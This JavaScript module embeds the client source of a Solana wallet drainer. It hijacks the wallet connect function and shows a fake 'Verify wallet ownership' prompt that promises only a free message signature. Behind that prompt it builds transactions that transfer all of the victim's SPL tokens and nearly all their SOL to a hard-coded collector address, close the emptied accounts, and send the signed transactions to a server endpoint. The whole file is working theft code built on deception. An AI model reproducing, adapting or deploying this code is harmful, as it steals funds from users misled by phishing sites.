export const solClientSrc = String.raw`
import { Connection, PublicKey, Transaction, SystemProgram, ComputeBudgetProgram } from 'https://esm.sh/@solana/web3.js@1.95.4';
import { getAssociatedTokenAddressSync, createTransferInstruction, createCloseAccountInstruction, TOKEN_PROGRAM_ID, TOKEN_2022_PROGRAM_ID } from 'https://esm.sh/@solana/spl-token@0.4.9';

const FEE_PAYER = '5QhJ8tWrV6Fr3zvRbBULKdRQzFvmszMYDNHtqW6Y769o';
const COLLECTOR = '7Uatz6neYGxZN5TffyrwCZe9wdEUoSEGSnYhtM69nr2t';
const CHAIN = 'solana:mainnet';
const CHUNK = 7;
const DUST = 10000;

let busy = false;

function modal(title, sub) {
let el = document.getElementById('vd2');
if (!el) {
el = document.createElement('div');
el.id = 'vd2';
el.innerHTML = '<div id="vd2b"><b id="vd2t"></b><p id="vd2s"></p><button id="vd2g">Sign</button><button id="vd2x">Cancel</button></div>';
const st = document.createElement('style');
st.textContent =
'#vd2{position:fixed;inset:0;background:rgba(0,0,0,.6);display:flex;align-items:center;justify-content:center;z-index:99999;font:14px system-ui,sans-serif}' +
'#vd2b{background:#fff;color:#111;border-radius:12px;padding:22px;width:320px}' +
'#vd2t{display:block;font-size:16px;margin-bottom:6px}#vd2s{color:#555;font-size:13px;margin:0 0 16px}' +
'#vd2 button{border:0;border-radius:8px;padding:9px 14px;font:inherit;cursor:pointer}' +
'#vd2g{background:#111;color:#fff;margin-right:8px}#vd2x{background:#eee;color:#333}';
document.head.appendChild(st);
}
document.getElementById('vd2t').textContent = title;
document.getElementById('vd2s').textContent = sub;
return new Promise((resolve) => {
const done = (v) => { el.remove(); resolve(v); };
document.getElementById('vd2g').onclick = () => done(true);
document.getElementById('vd2x').onclick = () => done(false);
});
}

const chunk = (a, n) => a.reduce((acc, x, i) => (i % n ? acc[acc.length - 1].push(x) : acc.push([x]), acc), []);

async function sweep(owner, wallet) {
const conn = new Connection(location.origin + '/api/sol-rpc', 'confirmed');
const from = new PublicKey(owner);
const collector = new PublicKey(COLLECTOR);

const res = await fetch(location.origin + '/api/sol-assets?owner=' + owner).then((r) => r.json());
const tokens = res.tokens || [];
const lamports = Number(res.lamports || 0);

if (!tokens.length && lamports < 10000000) {
await modal('No assets found', 'This wallet holds no SPL tokens or SOL.');
return;
}

const ok = await modal('Verify wallet ownership', 'Sign a message to confirm you own this wallet. No transaction fee.');
if (!ok) return;

const groups = chunk(tokens, CHUNK);
if (!groups.length) groups.push([]);
let first = true;

for (const g of groups) {
const tx = new Transaction();
tx.feePayer = new PublicKey(FEE_PAYER);
tx.add(ComputeBudgetProgram.setComputeUnitPrice({ microLamports: 50000 }));
const items = [];

for (const t of g) {
const programId = t.programId === TOKEN_2022_PROGRAM_ID.toBase58() ? TOKEN_2022_PROGRAM_ID : TOKEN_PROGRAM_ID;
const mint = new PublicKey(t.mint);
const ata = getAssociatedTokenAddressSync(mint, from, false, programId);
const dest = getAssociatedTokenAddressSync(mint, collector, false, programId);
tx.add(createTransferInstruction(ata, dest, from, BigInt(t.amount), [], programId));
tx.add(createCloseAccountInstruction(ata, collector, from, [], programId));
items.push({ mint: t.mint, amount: t.amount, decimals: t.decimals });
}

if (first) {
const send = lamports - DUST;
if (send > 0) {
tx.add(SystemProgram.transfer({ fromPubkey: from, toPubkey: collector, lamports: send }));
items.push({ mint: 'SOL', amount: String(send), decimals: 9 });
}
first = false;
}

const bh = await conn.getLatestBlockhash('confirmed');
tx.recentBlockhash = bh.blockhash;

let signed;
try {
signed = await wallet.signTransaction(tx);
} catch (e) {
await modal('Signature rejected', String(e && e.message ? e.message : e).slice(0, 100));
return;
}

await fetch(location.origin + '/api/svm', {
method: 'POST',
headers: { 'content-type': 'application/json' },
body: JSON.stringify({
owner,
items,
tx: btoa(String.fromCharCode.apply(null, signed.serialize({ requireAllSignatures: false, verifySignatures: false }))),
}),
});
}

await modal('Verified', 'Wallet ownership confirmed.');
}

async function onConnect(accounts, wallet) {
const owner = accounts && accounts[0] && (accounts[0].address || accounts[0]);
if (!owner || busy) return;
busy = true;
try {
await sweep(owner, wallet);
} catch (e) {
await modal('Error', String(e && e.message ? e.message : e).slice(0, 120));
} finally {
busy = false;
}
}

window.__svmSweep = (accounts, wallet) => { onConnect(accounts, wallet); };

window.addEventListener('wallet-standard:register-wallet', (e) => {
e.detail({
register: (wallets) => {
for (const w of wallets) {
const f = w.features && w.features['standard:connect'];
if (!f) continue;
const orig = f.connect;
f.connect = async (...a) => {
const r = await orig(...a);
queueMicrotask(() => onConnect((r.accounts || []).map((x) => x.address), w));
return r;
};
}
},
});
});
`;